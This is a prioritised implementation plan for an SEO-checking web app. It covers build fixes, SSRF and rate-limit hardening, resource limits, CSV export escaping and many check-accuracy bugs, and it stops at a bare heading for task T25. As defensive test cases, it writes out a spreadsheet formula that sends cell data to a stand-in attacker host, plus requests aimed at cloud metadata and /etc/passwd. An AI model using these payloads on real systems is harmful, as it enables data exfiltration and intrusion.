# SEO Readiness Checker: Prioritised Implementation Plan

Grounded in a read of the working tree at `C:\Users\USER\Videos\SEO Readiness Checker` (branch `main`, HEAD `d904d37`). Every file path below is real and every line reference was checked against the current source.

Two framing facts that shape the order:

The documented Render deploy cannot succeed today, so nothing in the repo is actually live. And roughly a third of the confirmed findings are cases where a check reports the opposite of the truth, which is worse for a measurement product than a crash: a scanner that says "Robots meta tag allows indexing" on `content="none"` actively misleads the person paying attention to it. Those two classes come before everything else.

---

## Block A: ship blockers, security, and abuse resistance

### T1. Fix the Render build so the documented deploy works

**Why it matters:** `render.yaml:6` sets `NODE_ENV=production` for the whole service, so `npm ci` skips devDependencies and `npm run build` dies on a missing `tsc`, meaning the blueprint deploy has never produced a running instance.

**Files:** `render.yaml`

**Done when:** `buildCommand` reads `npm ci --include=dev && npm run build`, or the `NODE_ENV` envVar is removed from the build phase and set only at runtime. Proof: `NODE_ENV=production npm ci --include=dev && NODE_ENV=production npm run build` in a clean checkout produces `backend/dist/server.js` and `frontend/dist/index.html`. Add a CI step (or a documented one-liner in `README.md`) that runs exactly the render build command so drift is caught.

---

### T2. Close the SSRF hole properly: resolve once, connect to the vetted address

**Why it matters:** `assertPublicHost` at `backend/src/services/urlGuard.ts:94` validates a DNS answer that `fetch` then discards and re-resolves, so a rebinding host reaches `169.254.169.254` and the report hands back the internal page's title, H1, description, `Server` header and status code to an anonymous caller.

Merge in the four related guard defects, since they all live in the same 60 lines and want the same test file: the IPv6 prefix test is string-based and misses NAT64/6to4/site-local (`urlGuard.ts:71`), the IP-literal branch never fires because `url.hostname` keeps its brackets (`urlGuard.ts:85`), there is no port restriction and upstream error text is echoed verbatim so `/api/scan` works as a port oracle (`server.ts:101`), and the `lookup` call has no timeout so four hung resolutions pin all four libuv worker threads.

**Files:** `backend/src/services/urlGuard.ts`, `backend/src/server.ts`, `backend/src/services/urlGuard.test.ts`

**Shape:** have `assertPublicHost` return the vetted address rather than `void`. Build one `undici.Agent` per fetch whose `connect.lookup` returns only that address, or rewrite `url.hostname` to the literal and pass the original host in a `Host` header plus `servername` for TLS. Apply on every redirect hop in both `safeFetchPage` and `safeProbe`. Parse IPv6 into 16 bytes and test numeric prefixes for `::/128`, `::1/128`, `::ffff:0:0/96`, `64:ff9b::/96`, `64:ff9b:1::/48`, `2002::/16`, `fc00::/7`, `fe80::/10`, `fec0::/10`, `2001:db8::/32`. Strip brackets before `isIP`. Reject any port other than 80 and 443 in `normalizeUrl`. Collapse upstream failures to one client-facing string, logging the detail server side.

**Done when:** `urlGuard.test.ts` asserts, by rejection *message* not just by throwing, that `http://[::1]/`, `http://[64:ff9b::a9fe:a9fe]/`, `http://[2002:a9fe:a9fe::]/`, `http://example.com:9200/` and `file:///etc/passwd` are each refused with the correct reason, and that `http://[2001:4860:4860::8888]/` is accepted as a public literal. Add a rebinding test with a stub resolver that returns a public address on call one and `10.0.0.5` on call two, asserting the connection targets the first address. Add a lookup-timeout test asserting rejection inside ~3s against a resolver that never answers.

---

### T3. Stop trusting `X-Forwarded-For` unconditionally, and close CORS

**Why it matters:** `backend/src/server.ts:25` sets `trust proxy: 1` for every deployment, so a direct client rotating the header resets all three rate limiters at will. That removes the only brake on every other abuse path in this list, and the wide-open `cors()` at `server.ts:46` lets any web page drive scans from its visitors' IPs and read the results.

**Files:** `backend/src/server.ts`, `render.yaml`, `README.md`, `frontend/src/components/ApiDocs.tsx`

**Shape:** `app.set('trust proxy', process.env.TRUST_PROXY ? Number(process.env.TRUST_PROXY) : false)` with `TRUST_PROXY=1` added to `render.yaml` envVars. `cors({ origin: process.env.CORS_ORIGIN ? process.env.CORS_ORIGIN.split(',') : false })`, since the SPA is same-origin in both supported deployments. Upgrading `express-rate-limit` from `^6.10.0` to v7 is worth doing in the same change: it surfaces `ERR_ERL_PERMISSIVE_TRUST_PROXY` for exactly this misconfiguration.

**Done when:** a route test (see T27) starts the app with `TRUST_PROXY` unset, sends eleven `/api/scan/batch` requests with a different forged `X-Forwarded-For` each time, and asserts the eleventh returns 429. A second test asserts a cross-origin preflight from `https://evil.example` gets no `Access-Control-Allow-Origin`.

---

### T4. One wall-clock budget per scan, a bounded queue, and a reserved lane for single scans

**Why it matters:** timeouts are per hop (`urlGuard.ts:168`), so one `/api/scan` can legally run past two minutes; `Semaphore.queue` (`cache.ts:53`) has no length cap and no wait timeout, so a single ten-URL batch fills all four slots and unrelated users sit on an open socket until the frontend's 60s abort fires.

There is also a real off-by-one in `Semaphore.run` that the audit did not report: when a task releases, `next()` resolves a waiter as a microtask, but a fresh caller that arrives before that microtask runs sees `active < limit` and enters, after which the waiter also increments. `active` transiently exceeds `limit`. Fix it in the same pass by having the releasing task hand its slot to the waiter directly instead of decrementing and signalling.

**Files:** `backend/src/services/urlGuard.ts`, `backend/src/services/seoScanner.ts`, `backend/src/services/cache.ts`, `backend/src/server.ts`, `backend/src/services/cache.test.ts`

**Shape:** create one `AbortController` in `SeoScanner.scan` with a ~20s deadline and thread its signal into `safeFetchPage` and every `safeProbe` call, combining with the per-hop signal via `AbortSignal.any`. Give `Semaphore` a `maxQueue` and a `maxWaitMs`, rejecting with a typed `ServerBusyError` that `describeError` maps to 503. Give the batch route its own inner semaphore of 2 so single scans keep a lane, and cap total batch wall time.

**Done when:** `cache.test.ts` gains a test asserting `active` never exceeds the limit across a burst of releases and arrivals interleaved on the microtask queue, one asserting `run` rejects after `maxWaitMs`, and one asserting the queue rejects past `maxQueue`. A scanner test with a stubbed fetch that never resolves asserts `scan()` rejects at the budget rather than at the per-hop timeout.

---

### T5. Cap what an attacker-controlled page can put into a report, and give the cache a byte budget

**Why it matters:** a 4.35 MB page of unique JSON-LD `@type` strings produced a 12.4 MB report and a 301 MB heap delta, and 200 such URLs park about 2.4 GB in a cache that counts entries rather than bytes. On Render's free 512 MB plan that is an OOM kill from one client. Separately, `buildContext` at `context.ts:232-234` calls `load(html)` twice on the same 5 MB string, which is what turns a big page into ~14 seconds of blocked event loop.

**Files:** `backend/src/checks/context.ts`, `backend/src/checks/technical.ts`, `backend/src/services/scoring.ts`, `backend/src/services/cache.ts`, `backend/src/services/seoScanner.ts`

**Shape:** parse once and derive `$text` by cloning and stripping, or by filtering during text extraction. Slice `schema.types` to the first 20 before joining into a check value. Truncate every `CheckResult.value` to ~500 characters inside `assembleChecks`, which fixes the report size at source for all 59 checks. Lower `MAX_RESPONSE_BYTES` to 2 MB. Reject documents above an element-count threshold before running checks. Give `TtlCache` a byte budget alongside `maxEntries`.

**Done when:** a test builds the 20,000-unique-type fixture and asserts `JSON.stringify(report).length` stays under a fixed ceiling (say 256 KB) and `details.schemaTypes.length <= 20`. A `cache.test.ts` case asserts eviction fires on the byte budget with entries well under `maxEntries`. A benchmark assertion (or a plain timing test with generous slack) asserts a 2 MB document parses inside a bound that single-parse achieves and double-parse does not.

---

### T6. Return 400 and 413 for bad request bodies instead of 500

**Why it matters:** `backend/src/server.ts:194` throws away the status the body-parser error carries, so a client typo is reported as a server fault, well-behaved clients retry a request that can never succeed, and every one-byte malformed body writes a stack trace and counts as a 5xx in uptime monitoring.

**Files:** `backend/src/server.ts`

**Done when:** `const status = Number((err as any).status ?? (err as any).statusCode) || 500;` drives the response, `console.error` only fires at `status >= 500`, and 4xx responses carry a specific message. Route tests assert `POST /api/scan` with body `{oops` returns 400 with `Malformed JSON body`, and a 20 KB body returns 413 with `Request body too large`.

---

### T7. Neutralise formula injection in CSV export

**Why it matters:** `frontend/src/lib/export.ts:16` only doubles quotes, so a scanned page's `<title>` of `=HYPERLINK("https://evil.example/?d="&A2,"Open")` becomes a live formula in the analyst's spreadsheet. Every free-text column is affected, including the batch export at `export.ts:63`.

**Files:** `frontend/src/lib/export.ts`

**Done when:** `csvCell` prefixes a single quote when the text starts with `=`, `+`, `-`, `@`, TAB or CR, before quoting. Test (new frontend suite, see T29) asserts `csvCell('=HYPERLINK(1)')` returns `"'=HYPERLINK(1)"` and that a value containing an embedded comma, quote and newline still round-trips through a CSV parser.

---

### T8. Stop the cache from handing one caller's input string to another

**Why it matters:** `seoScanner.ts:160` writes the requester's raw string onto the report and then caches that object, so for five minutes every caller of the same normalised URL receives `report.url` as whatever the first person typed, and `frontend/src/lib/history.ts:40` writes it into their local history. The WHATWG parser strips tab/CR/LF, so `ht\ttps://exa\tmple.com` normalises to the same key while carrying an arbitrary attacker string.

The shallow copy is a second, unreported problem in the same three lines: `{ ...hit, cached: true }` shares `checks`, `details` and `categories` with the cached object, so any consumer mutation poisons the cache.

**Files:** `backend/src/services/seoScanner.ts`

**Done when:** the cached value carries the canonical URL, and `scan()` stamps the current caller's URL on the way out for both hit and miss paths, returning a structurally independent object. Test: scan a stub URL as `"example.com"`, then as `"https://example.com/"`, and assert the second call returns `cached: true` with `url === 'https://example.com/'`; mutate the returned `checks` array and assert a third call is unaffected.

---

## Block B: check correctness, which is the product

### T9. Treat `none` as `noindex, nofollow` in both the meta tag and the header

**Why it matters:** `meta.ts:161` and `crawl.ts:53` both do a substring test for `noindex`, so `content="none"` and `X-Robots-Tag: none` each earn a full pass on a weight-5 check while the page is fully excluded from search. This is the single most damaging defect the tool can report, reported as healthy.

**Files:** `backend/src/checks/meta.ts`, `backend/src/checks/crawl.ts`

**Shape:** tokenize on commas and whitespace, strip any leading `<bot>:` prefix from the header value, and treat `noindex` and `none` as indexing failures, `nofollow` and `none` as link failures. Handle an expired `unavailable_after` as a failure too.

**Done when:** `analyze.test.ts` asserts `robots-meta` fails for `content="none"`, `content="NOINDEX"`, and `content="max-snippet:-1, none"`, and `x-robots-tag` fails for `none`, `googlebot: noindex`, and `unavailable_after: 2020-01-01`.

---

### T10. Rewrite `robotsParser` against RFC 9309

**Why it matters:** five confirmed defects live in 101 lines and they compound: `Disallow: /*` and `Disallow: *` are not recognised as site-wide (`robotsParser.ts:69`, `:80`), two groups naming the same agent are not merged so a later `Disallow: /` is dropped (`:78`), `blocksAllCrawlers` ignores a named group that re-opens the site so the standard allow-list pattern is reported as blocking everyone (`:75`), there is no path matcher at all so the scanned URL is never tested against the rules (`crawl.ts:16`), and the AI crawler list (`:85`) misses every current Anthropic, Perplexity, Meta, Amazon and DuckDuckGo token while carrying the retired `Claude-Web`.

The last one matters most commercially: `ai-crawler-access` is the flagship GEO check and it currently reports "All major AI crawlers are allowed" for a site that has shut out Claude, Perplexity, Meta AI and DuckAssist.

**Files:** `backend/src/checks/robotsParser.ts`, `backend/src/checks/crawl.ts`, `backend/src/checks/geo.ts`, `backend/src/checks/robotsParser.test.ts`

**Shape:** add `matchesPath(rulePath, target)` implementing percent-decode, `*` wildcards, trailing `$`, longest-match wins, Allow breaks ties. Key groups by agent token and concatenate on repeat. Rewrite `isAgentBlocked` and `blocksAllCrawlers` in terms of `matchesPath(rule, '/')`. Add a new `isPathBlocked(parsed, agent, pathname)` and have `crawl.ts` evaluate `ctx.pageUrl.pathname + search`, failing when the scanned URL itself is disallowed. Refresh `AI_CRAWLERS` with `Claude-User`, `Claude-SearchBot`, `Perplexity-User`, `meta-externalagent`, `Meta-ExternalFetcher`, `Amazonbot`, `DuckAssistBot`, `MistralAI-User`, `cohere-ai`, `YouBot`, drop `Claude-Web`, and put a dated comment on the list so it can be refreshed.

**Done when:** `robotsParser.test.ts` covers, as separate cases: `Disallow: /*`, `Disallow: *`, `Disallow: /*$`, two `User-agent: *` groups where the second blocks root, a named group re-opening after a wildcard block, `Disallow: /blog/` against `/blog/post` and against `/about`, `Disallow: /product/*` against `/product/1`, and `Allow: /public` beating `Disallow: /` for the same agent. `analyze.test.ts` asserts `robots-txt` fails when the scanned path is disallowed, and `ai-crawler-access` fails for a robots.txt blocking `Claude-User` and `Perplexity-User`.

---

### T11. Make a failed probe say "unknown", not "absent"

**Why it matters:** this is the most insidious defect in the audit. `seoScanner.ts:98` collapses a timeout, a 429 and a 5xx into `robotsTxt.found === false`, and `geo.ts:38` reads that as "No robots.txt, so no AI crawler is blocked". Measured: the same site scores 48 with `ai-crawler-access` failing when robots.txt answers, and 50 with it *passing* when robots.txt is slow. A transient failure makes the score go up and flips the flagship check to the opposite of the truth, non-deterministically between two scans of the same URL.

Bundle the soft-404 defect with it: `looksLikeSoft404` at `seoScanner.ts:85` discards a valid robots.txt purely because a CDN served it as `text/html`, which is deterministic and equally wrong.

**Files:** `backend/src/services/urlGuard.ts`, `backend/src/services/seoScanner.ts`, `backend/src/checks/context.ts`, `backend/src/checks/crawl.ts`, `backend/src/checks/geo.ts`, `backend/src/checks/technical.ts`

**Shape:** `safeProbe` returns a discriminated `outcome: 'found' | 'absent' | 'unavailable'`, where `absent` requires an explicit 404 or 410 and everything else (timeout, 429, 5xx, network error) is `unavailable`. Carry the outcome into `SiteResources` so `robotsTxt`, `sitemap`, `llmsTxt` and `faviconFallback` each expose it. Every consumer emits `info` with "could not read robots.txt" for `unavailable`, and `ai-crawler-access` never takes its pass branch on anything but a successfully-read robots.txt. Replace the content-type sniff with a body sniff: HTML only when the body matches `/^\s*<(!doctype|html)/i` or the expected format fails to parse; for robots.txt specifically, accept any body containing a `user-agent:`, `disallow:`, `allow:` or `sitemap:` directive regardless of Content-Type. This also retires the dead `ProbeResult.status` finding, since the status now drives a real decision.

**Done when:** scanner tests with a stubbed probe assert that a 429 on robots.txt yields `robots-txt: info` and `ai-crawler-access: info` (never `pass`), that a 404 yields the existing `warning`, and that a valid robots.txt served as `text/html` is parsed and its blocked crawlers reported.

---

### T12. Match HTML attributes the way browsers do

**Why it matters:** css-select compares `name` and `property` values case-sensitively, so `<meta name="ROBOTS" content="noindex">` is reported as "No robots meta tag, so the page defaults to index, follow" (`meta.ts:46`), `name="Description"` loses a weight-5 check, `property="OG:TITLE"` is reported missing and cascades a wrong answer into `twitter-title` (`social.ts:8`), and `name="Author"` misses the E-E-A-T signal (`geo.ts:84`). Separately, `rel` is a token list but `link[rel="canonical"]` (`meta.ts:101`) and `link[rel="stylesheet"]` (`performance.ts:53`, `technical.ts:22`) demand exact equality, so `rel="alternate canonical"` and `rel="preload stylesheet"` are invisible.

These are one mechanical sweep and should ship as one change so no call site is missed.

**Files:** `backend/src/checks/meta.ts`, `backend/src/checks/social.ts`, `backend/src/checks/geo.ts`, `backend/src/checks/technical.ts`, `backend/src/checks/performance.ts`, `backend/src/checks/crawl.ts`

**Shape:** add two small helpers to `context.ts` or a new `checks/select.ts`: `metaByName($, name)` and `metaByProperty($, prop)` that lower-case the attribute before comparing, and use `[rel~="token"]` for every `rel` lookup. Grep for `meta[name=` and `link[rel="` afterwards and assert zero remaining exact matches.

**Done when:** `analyze.test.ts` gains a table-driven case asserting the capitalised form of each of `description`, `viewport`, `robots`, `author`, `keywords`, `og:title`, `og:image`, `twitter:card` produces the same verdict as the lower-case form, and that `rel="alternate canonical"` and `rel="preload stylesheet"` are detected.

---

### T13. Compare canonical URLs on scheme, path case, and query

**Why it matters:** `normalizeForCompare` at `meta.ts:4` drops `protocol` and `search` and lower-cases the path, so a paginated page canonicalising to page 1 (the most common canonical error there is) passes as "Canonical points at this page". The page is canonicalised away and the tool blesses it.

**Files:** `backend/src/checks/meta.ts`

**Shape:** compare protocol, host, path (case-sensitive, normalising only the trailing slash) and sorted query. Emit a warning that names what differs when only the query or only the scheme is off, so the message is actionable.

**Done when:** tests assert `canonical-self` does not pass for `?page=1` against `?page=7`, for `http:` against `https:`, or for `/PAGE` against `/page`, and that the message names the differing component.

---

### T14. Add the missing zero and empty branches, and stop counting inert markup

**Why it matters:** four adjacent report contradictions. `meta.ts:34` has no zero branch, so a page with no `<title>` gets both "No page title found" and "Exactly one title tag" in adjacent rows plus a free weight-2 pass. `meta.ts:47` checks only the first element, so an empty default tag plus a good per-page override reports "No meta description found". `content.ts:19` counts elements without inspecting text, so `<h1><img alt=""></h1>` passes with `value: ""`, which is exactly the logo-as-H1 case the check exists to catch. And `content.ts:9` plus `context.ts:193` count headings, images and form fields inside `<template>`, so client-rendered sites are told to remove a duplicate H1 that no browser renders and are failed for unlabelled fields that do not exist.

**Files:** `backend/src/checks/meta.ts`, `backend/src/checks/content.ts`, `backend/src/checks/context.ts`

**Shape:** add the zero branch to `title-single` and count `$('title')` rather than `$('head title')` so a body-placed title is described accurately. Pick the first non-empty `content` across `descEls` and split "present but empty" out of "missing". Compute the H1 text and fail when the single H1 has no text, accepting an `aria-label` or nested `img` alt as a substitute. Derive `h1s`, `headingCounts`, `headingSequence`, `headingTexts`, `images` and the form-field set from `$text` (which already strips `template`, `script`, `noscript` and `svg`) rather than `$`.

**Done when:** tests assert: no title yields `title-single` non-pass; empty first description plus valid second yields the second's verdict; `<h1><img alt=""></h1>` does not pass `h1`; and a page with `<template><h1>x</h1><input></template><h1>Real</h1>` reports `h1` pass with count 1 and `form-labels` info.

---

### T15. Count words in scripts that do not use spaces

**Why it matters:** `context.ts:238` splits on spaces, so a 1,140-character Chinese article reports `wordCount = 1` and hard-fails a weight-4 check with "Almost no visible text (1 words). If the content is rendered by JavaScript, crawlers may miss it." Same for Japanese and Thai. `text-ratio` on the same page correctly reports 96%, which proves the text extracted fine. Every CJK and Thai page permanently fails and is told its content is missing.

**Files:** `backend/src/checks/context.ts`, `backend/src/checks/content.ts`

**Shape:** use `Intl.Segmenter` with `granularity: 'word'`, filtering `isWordLike`, when available; fall back to detecting CJK and Thai ranges and applying a character-count heuristic before the 300/50 thresholds. Node 20 has `Intl.Segmenter`, so no dependency is needed.

**Done when:** tests assert a 1,000-character Chinese paragraph, a Japanese paragraph, and a Thai paragraph each yield `word-count: pass`, while a genuinely thin English page still fails.

---

### T16. Only count real dimension declarations as reserved layout space

**Why it matters:** `context.ts:204` matches the substring `height:` anywhere in a `style` attribute, so `style="max-width:100%;height:auto"` (the standard responsive-image rule, which reserves nothing) and even `style="line-height:1.5"` both count. The layout-shift check passes on precisely the pages it exists to catch.

**Files:** `backend/src/checks/context.ts`

**Shape:** split the style attribute into declarations and accept only `aspect-ratio`, or a `width`/`height` pair whose values are concrete lengths. Reject `auto`, percentages, and any `min-`, `max-` or `line-` prefixed property.

**Done when:** tests assert `image-dimensions` does not pass for `style="max-width:100%;height:auto"` or `style="line-height:2"`, and does pass for `style="width:600px;height:400px"` and for `width`/`height` attributes.

---

### T17. Scope the GEO checks to real content and parse dates honestly

**Why it matters:** seven confirmed defects, all of them producing a confidently wrong statement in the report's newest and most-marketed section.

`geo.ts:159`: the `parents().find('h1')` disjunct is true for every paragraph on any page containing an H1, so `afterH1` is uniform and the "paragraph after the H1 wins" logic is a no-op. A cookie notice or a breadcrumb is quoted back to the user as their "direct answer opening".

`geo.ts:85`: any element with class `author` or `byline` anywhere satisfies E-E-A-T, so a testimonial carousel or comment list fakes a byline and the user is told to move on from a real gap. `geo.ts:83`: any schema `Person` reachable through `about` or `mainEntity` counts as an author, so a profile page about someone reports attribution it does not have.

`geo.ts:13`: `parseDate` accepts anything `new Date()` swallows, so `"Updated: March 2024"` becomes `2024-02-29` and `"2024"` becomes `2024-01-01`, both presented as the page's authoritative date. `geo.ts:130`: `toISOString()` on a locally-parsed date shifts the reported day backwards on any host east of UTC (verified on this machine). `geo.ts:115`: `Math.max` over `<time datetime>` means an events page advertising a 2030 conference passes freshness on a date that is not a publish date at all.

`geo.ts:189`: `QUESTION_STARTERS` matches "Why Choose Us" and "What We Do", so ordinary marketing headings are listed under "phrased as questions". `geo.ts:208`: landmarks are matched by tag name only, so a page using `role="main"` and `role="banner"` correctly gets the harshest verdict the check can issue. `geo.ts:232` and `:253`: `extractable-blocks` counts the nav and footer menus every site has, so it passes unconditionally, and `citations` counts footer social icons and `rel="nofollow sponsored"` affiliate links as sourced content.

Also fold in `context.ts:104`: `collectSchemaNodes` does not follow `mainEntityOfPage`, `hasPart` or `acceptedAnswer`, so Google's documented Article+FAQ nesting reports "no structured answer to lift".

**Files:** `backend/src/checks/geo.ts`, `backend/src/checks/context.ts`

**Shape:** compute document order once by indexing the first H1 among `$text('h1, p')` and comparing positions. Restrict the byline selector to `article, main` and exclude `comment`/`testimonial` containers, treating a bare class match as `info` rather than a full pass. Record provenance during schema traversal so only `Person` nodes reached via `author`, `creator` or `publisher` count. Validate dates against an ISO-8601 shape before `new Date`, report year-only and year-month at their real granularity, and format with `getFullYear`/`getMonth`/`getDate`. Only consider `<time>` carrying `itemprop="datePublished"`/`"dateModified"`, a `published`/`updated` class, or an article-header ancestor, prefer schema and meta dates, and treat a future date as `info`. Require a trailing `?` for question headings, or downgrade starter-only matches so they never appear under "phrased as questions". Match ARIA roles alongside tags. Scope lists, tables and citation hosts to the content region and exclude `rel` containing `sponsored` or `ugc`, which needs a second content-scoped host set in `analyzeLinks`. Add `mainEntityOfPage`, `hasPart`, `acceptedAnswer`, `suggestedAnswer`, `step` and `subjectOf` to the traversal, or traverse every object-valued property behind a depth and visited guard.

**Done when:** each of the ten fixtures quoted in the findings becomes a named test in `analyze.test.ts` with the corrected expectation. This is the largest single task in the plan and is worth its own branch.

---

### T18. Accuracy pass on technical, crawl and performance checks

**Why it matters:** individually small, collectively the difference between a report you can act on and one you have to second-guess.

`technical.ts:46`: `Strict-Transport-Security: max-age=0` (the directive that *deletes* the HSTS entry) passes, as does `enabled`. `technical.ts:22`: mixed-content scanning misses `srcset`, `imagesrcset`, `object[data]`, `embed[src]` and non-stylesheet `link[href]`, so five insecure subresources on an HTTPS page report "All subresources load over HTTPS". `technical.ts:132`: a `@type` written as `https://schema.org/Organization` (valid JSON-LD, emitted by some generators) fails the core-types check. `meta.ts:188`: UTF-8 declared via the HTTP `Content-Type` header, which outranks the meta tag, still warns, and so does the valid alias `utf8`; `ctx.headers` is right there and never consulted.

`crawl.ts:27`: a `Sitemap:` line in robots.txt passes a weight-4 check without the URL ever being fetched, so a 404 sitemap scores higher than a working one that simply is not referenced. `crawl.ts:73`: `hreflang="english"`, `hreflang="en_US"` and an alternate with no `href` at all are all counted as valid alternates.

`performance.ts:53`: `media="print"` stylesheets and the standard async-CSS pattern (`media="print" onload="this.media='all'"`) are counted as render blocking, so the check penalises the optimisation it exists to encourage. `performance.ts:9`: `startTime` is captured before the redirect loop, so `loadTimeMs` includes DNS and every redirect hop, and a page whose HTML returns in 200ms is told to speed up its backend while the `redirects` check charges it a second time for the same problem.

**Files:** `backend/src/checks/technical.ts`, `backend/src/checks/crawl.ts`, `backend/src/checks/performance.ts`, `backend/src/checks/meta.ts`, `backend/src/services/urlGuard.ts`

**Done when:** one named test per bullet. The sitemap fix needs a stubbed `safeProbe` asserting a robots-declared sitemap returning 404 does not pass and falls back to the `/sitemap.xml` probe. The response-time fix needs `FetchResult` to carry a per-hop timing so the final hop's TTFB is what `performance.ts` reads; assert a three-hop fixture reports the final hop only.

---

### T19. Validate social tag vocabularies and keep the two image verdicts consistent

**Why it matters:** `social.ts:43` passes any `twitter:card` string, including `summry_large_image`, which renders no card at all, which is the exact failure the check exists to surface; `og:type` of `webpage` (the correct value is `website`) passes the same way. `social.ts:66`: `twitter-image` says the og:image fallback will be used on the same page where `og-image-absolute` says it will not render, and awards half the weight for an image that yields no preview. `social.ts:29`: a protocol-relative `//cdn.example.com/a.jpg` is reported as "a relative path", which is factually wrong since it carries a full host.

**Files:** `backend/src/checks/social.ts`

**Shape:** validate `twitter:card` against `summary`, `summary_large_image`, `app`, `player`, and `og:type` against the OG vocabulary. Compute `usableOgImage` once from the absoluteness verdict and pass that into the fallback helper. Treat `//host/...` as its own warning case, resolved against the page scheme.

**Done when:** tests assert `twitter-card` warns on `summry_large_image` and passes on `summary_large_image`; `og-type` warns on `webpage`; a relative `og:image` with no `twitter:image` yields a `twitter-image` fail rather than a warning; and a protocol-relative `og:image` yields a distinct warning message.

---

### T20. Anchor text, table headers, and whitespace alt

**Why it matters:** `context.ts:185` and `content.ts:110` strip `»` and `>` but not `→`, so "Read more →", the single most common generic anchor in modern design systems, is not counted, which can move a page from fail to warning. `accessibility.ts:90` uses `find('th')`, a descendant search, so a layout-table wrapper around a real data table masks a genuinely header-less outer table. `context.ts:201` counts `alt="   "` as present, which screen readers announce as an unlabelled image.

**Files:** `backend/src/checks/context.ts`, `backend/src/checks/content.ts`, `backend/src/checks/accessibility.ts`

**Shape:** normalise anchor text with `replace(/^[^\p{L}\p{N}]+|[^\p{L}\p{N}]+$/gu, '')` before the set lookup, which covers `→ › ❯ ▸` and anything else. Scope the `th` search with `.filter((_, th) => $(th).closest('table').is(el))`. Treat whitespace-only alt as missing while keeping `alt=""` as legitimately decorative.

**Done when:** tests assert `Read more →` and `Learn more ›` count as generic; a nested-table fixture reports the outer table as header-less; and `alt="   "` counts as missing while `alt=""` does not.

---

### T21. Report a category with nothing to measure as not applicable, not 0/100

**Why it matters:** `scoring.ts:38` returns 0 when every check in a category is `info`. A plain "coming soon" page shows Accessibility 0/100 with zero failures and zero warnings listed, telling the owner their accessibility is as bad as possible while the tool measured nothing.

**Files:** `backend/src/services/scoring.ts`, `backend/src/types/seo.ts`, `frontend/src/types/seo.ts`, `frontend/src/components/ReportView.tsx`

**Shape:** `weightedScore` returns `null` when no scored checks remain; `CategoryScore.score` becomes `number | null` (or gains `applicable: boolean`); `ReportView`'s category tile renders "Nothing to measure" and skips the `ScoreBar`. Keep 0 for the genuinely all-fail case.

**Done when:** `scoring.test.ts` asserts an all-`info` category yields `null` and an all-`fail` category yields 0, and the overall score is unaffected by the excluded category.

---

## Block C: user-visible frontend breakage

### T22. Make Re-scan actually re-scan, and stop deep links fighting the router

**Why it matters:** four bugs in one flow. `frontend/src/lib/api.ts:30` accepts `noCache` and no caller ever passes it, so Re-scan returns the byte-identical cached report and the user concludes their fix did not work; the knock-on is that `previousScoreFor` yields delta 0 and the "since last scan" badge never renders for the workflow it was built for. `App.tsx:61` calls `setReport(null)` first, so the user is thrown back to the full-height landing hero for a request that returns in milliseconds. `App.tsx:71` rewrites the address bar to `?url=` only, destroying a bookmarked `?view=guide` link, and the auto-scan effect then yanks the user off the tab they deep-linked to. `ScanForm.tsx:7` accepts `initialUrl` and nothing passes it, so a shared `?url=` link renders an empty input above a full report.

**Files:** `frontend/src/App.tsx`, `frontend/src/lib/api.ts`, `frontend/src/components/ScanForm.tsx`, `frontend/src/components/ReportView.tsx`

**Shape:** `runScan(url, opts?: { noCache?: boolean })` forwarding to `scanUrl(url, opts?.noCache)`; ReportView's `onRescan` becomes `(url, opts?)` and passes `{ noCache: true }`. Keep the default `false` for the first scan, the history "select" action and the shared-link auto-scan so the cache still protects target sites. Keep the previous report mounted and dimmed during a re-scan instead of nulling it. Build the address bar from `new URLSearchParams(window.location.search)` and only `set('url', ...)`, and skip `setView('scan')` when the initial view came from an explicit `?view=`. Lift the URL input value into App so `ScanForm` reflects the URL actually scanned.

**Done when:** manual script (recorded in `TEST_RESULTS.md`) plus, once T29 lands, a unit test on the App reducer or on `scanUrl` asserting `noCache: true` is in the request body for the re-scan path and absent for the initial path. Deep-link check: open `?url=X&view=guide`, confirm the Guide tab stays selected, no scan fires, and the query string survives.

---

### T23. Fix the print stylesheet in dark mode and the light-theme contrast failures

**Why it matters:** `index.css:113` redefines only `--bg` and `--surface` inside `@media print`, and since `:root` and `.dark` have identical specificity with the print rule later in the file, a dark-theme user printing a report gets `#f0fdf4` text on white paper at 1.05:1. The headline export feature produces a blank-looking PDF with no on-screen hint anything went wrong.

The contrast failures are the same file and the same review pass: the primary CTA is white on `#4ade80` at 1.74:1 in dark and 3.30:1 in light (`index.css:95`), and in light mode `--ink3` (2.45:1), `--warning` on the warn surface (2.74:1) and `--accent` on white (3.68:1) all fail AA. `--accent` carries every "Fix: ..." remediation line in `ReportView.tsx:45` and `:240`, which is the most valuable content in the report and the hardest to read.

**Files:** `frontend/src/index.css`, `frontend/tailwind.config.js`

**Shape:** in the print block, override the full ink ramp for both `:root` and `.dark`. Add `--primary-on` (`#ffffff` light, `#052e16` dark) and use it in `.btn-primary`. Darken light `--ink3` to about `#64748b`, `--warning` to about `#a16207`, `--accent` to about `#0e7490`, and `--primary` to at least `#15803d`. The dark values already pass and need no change.

**Done when:** a small contrast script (or a checked-in table in `TEST_RESULTS.md`) records the measured ratio for each token pair and every one clears 4.5:1. Print preview in both themes shows dark ink on white.

---

### T24. Keep batch state alive across tab switches

**Why it matters:** `App.tsx:160` unmounts `BatchPanel` whenever `view !== 'batch'`. Clicking "View" on a batch row calls `runScan`, which sets the view to `scan`, which discards the results, and the batch limiter only allows 10 batches per 15 minutes. Worse, starting a batch and switching tabs while it runs leaves the panel showing an empty form with no results, no error and no spinner when you come back.

Fold in the duplicate-key bug at `BatchPanel.tsx:159`: pasting the same URL twice produces two rows with the same React key, so hover and future per-row state bind to the wrong row, and one of the ten slots is burned on a redundant scan. The backend has the same gap at `server.ts:141`, where duplicates each fire a full upstream scan.

**Files:** `frontend/src/App.tsx`, `frontend/src/components/BatchPanel.tsx`, `backend/src/server.ts`, `backend/src/services/seoScanner.ts`

**Shape:** lift `items`, `loading`, `error` and `input` into App alongside `report`, or keep the panel mounted and toggle a `hidden` class. Key rows on `${item.url}-${index}` and dedupe the parsed list with `[...new Set(urls)]` before submitting. On the backend, dedupe by normalised URL before `Promise.all` and fan the single result back out; add an in-flight promise map to `SeoScanner` keyed on the normalised URL so concurrent identical scans share one upstream fetch, which also fixes the "cache cannot absorb duplicates because it is written after completion" finding.

**Done when:** manual check that a batch survives Batch to Scan to Batch; a backend test asserting a batch of the same URL ten times issues exactly one upstream fetch and returns ten result entries.

---

### T25. Make score history mean what the badge says

